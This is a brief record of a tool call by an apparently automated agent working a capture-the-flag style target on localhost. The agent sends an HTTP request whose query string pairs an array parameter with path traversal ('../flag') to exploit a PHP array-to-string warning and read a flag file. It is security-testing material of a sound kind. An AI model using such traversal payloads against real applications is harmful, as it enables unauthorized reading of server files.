# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try to exploit the array to string conversion warning in sku_product_detail.php by sending array payload with path traversal to read flag file","directly_call_identifier":"exploit_array_to_string_leak","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"id[0]=../flag\u0026id[1]=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"}}
```

